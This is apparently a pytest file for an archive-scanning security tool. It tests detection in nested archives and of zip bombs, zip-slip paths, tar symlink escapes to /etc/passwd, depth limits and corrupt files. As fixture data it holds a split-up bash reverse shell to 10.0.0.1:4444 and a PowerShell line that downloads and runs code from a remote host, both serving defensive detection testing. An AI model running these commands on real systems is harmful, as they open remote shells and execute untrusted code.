"""Archive scanning on real archive files (built with the stdlib): members, nesting, bombs, zip-slip, limits."""

from __future__ import annotations

import gzip
import io
import tarfile
import zipfile
from pathlib import Path

from guardscan import archive
from tests.conftest import scan
from tests.threats import J

REVSHELL = J(["bash -i >& /dev/", "tcp/10.0.0.1/4444 0>&1\n"]).encode()


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in members.items():
            z.writestr(name, data)
    return buf.getvalue()


def _tgz(members: dict[str, bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as t:
        for name, data in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return gzip.compress(raw.getvalue())


def locations(root: Path, data_dir: Path) -> set[tuple[str, str]]:
    return {(f.location, f.rule_id) for f in scan(root, data_dir).findings()}


def test_members_nested_and_compressed(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "a"
    root.mkdir()
    (root / "plain.zip").write_bytes(_zip({"x/run.sh": REVSHELL, "readme.txt": b"hello"}))
    (root / "nested.zip").write_bytes(_zip({"inner.zip": _zip({"run.sh": REVSHELL})}))
    (root / "bundle.tar.gz").write_bytes(_tgz({"run.sh": REVSHELL}))
    (root / "single.sh.gz").write_bytes(gzip.compress(REVSHELL))
    (root / "clean.zip").write_bytes(_zip({"a.py": b"print(1)\n"}))
    found = locations(root, data_dir)
    assert {
        ("plain.zip!x/run.sh:1", "GS-COM-001"),
        ("nested.zip!inner.zip!run.sh:1", "GS-COM-001"),
        ("bundle.tar.gz!run.sh:1", "GS-COM-001"),
        ("single.sh.gz!single.sh:1", "GS-COM-001"),
    } <= found
    assert not any(loc.startswith("clean.zip") for loc, _ in found)


def test_bomb_is_flagged_not_expanded(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "b"
    root.mkdir()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z, z.open("zeros", "w") as fh:
        for _ in range(8):
            fh.write(bytes(8 * 1024 * 1024))  # 64 MB of zeros, ~65 KB packed
    (root / "bomb.zip").write_bytes(buf.getvalue())
    (root / "bomb.gz").write_bytes(gzip.compress(bytes(80 * 1024 * 1024), 9))
    found = locations(root, data_dir)
    assert ("bomb.zip@0x0", "GS-ARC-001") in found and ("bomb.gz@0x0", "GS-ARC-001") in found


def test_zip_slip_and_tar_link_escape(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "c"
    root.mkdir()
    (root / "slip.zip").write_bytes(_zip({"../../evil.ps1": b"Write-Host hi"}))
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as t:
        link = tarfile.TarInfo("conf")
        link.type, link.linkname = tarfile.SYMTYPE, "../../etc/passwd"
        t.addfile(link)
    (root / "link.tar").write_bytes(raw.getvalue())
    found = locations(root, data_dir)
    assert ("slip.zip@0x0", "GS-ARC-003") in found and ("link.tar@0x0", "GS-ARC-003") in found


def test_depth_limit(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "d"
    root.mkdir()
    blob = REVSHELL
    for level in range(archive.MAX_DEPTH + 2):
        blob = _zip({f"l{level}.zip" if level else "run.sh": blob})
    (root / "deep.zip").write_bytes(blob)
    rules = {rule for _, rule in locations(root, data_dir)}
    assert "GS-ARC-005" in rules and "GS-COM-001" not in rules


def test_corrupt_archive_is_info_only(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "e"
    root.mkdir()
    (root / "broken.zip").write_bytes(_zip({"a.txt": b"x" * 1000})[:60])
    report = scan(root, data_dir)
    assert [(f.rule_id, f.severity.value) for f in report.findings()] == [("GS-ARC-000", "info")]
    assert report.files_scanned == 1


def test_same_line_in_two_members_are_both_reported(tmp_path: Path, data_dir: Path) -> None:
    line = J(["IEX (New-Object Net.WebClient).", "DownloadString('http://203.0.113.5/a')\n"]).encode()
    (tmp_path / "t").mkdir()
    (tmp_path / "t" / "two.zip").write_bytes(_zip({"a/one.ps1": line, "b/two.ps1": line}))
    found = scan(tmp_path / "t", data_dir).findings()
    assert {f.member for f in found if f.severity.rank >= 3} >= {"a/one.ps1", "b/two.ps1"}
